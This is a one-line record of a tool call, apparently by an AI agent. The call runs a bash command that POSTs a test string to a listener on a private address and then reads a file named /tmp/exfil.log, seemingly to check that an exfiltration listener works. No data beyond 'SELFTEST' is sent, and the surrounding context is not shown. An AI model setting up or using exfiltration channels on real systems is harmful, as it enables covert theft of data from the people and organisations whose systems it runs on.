# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"curl -s -X POST --data-binary 'SELFTEST' http://172.19.0.1:9998/self; sleep 1; cat /tmp/exfil.log; echo END"},"identifier":"verify_listener_self"}
```

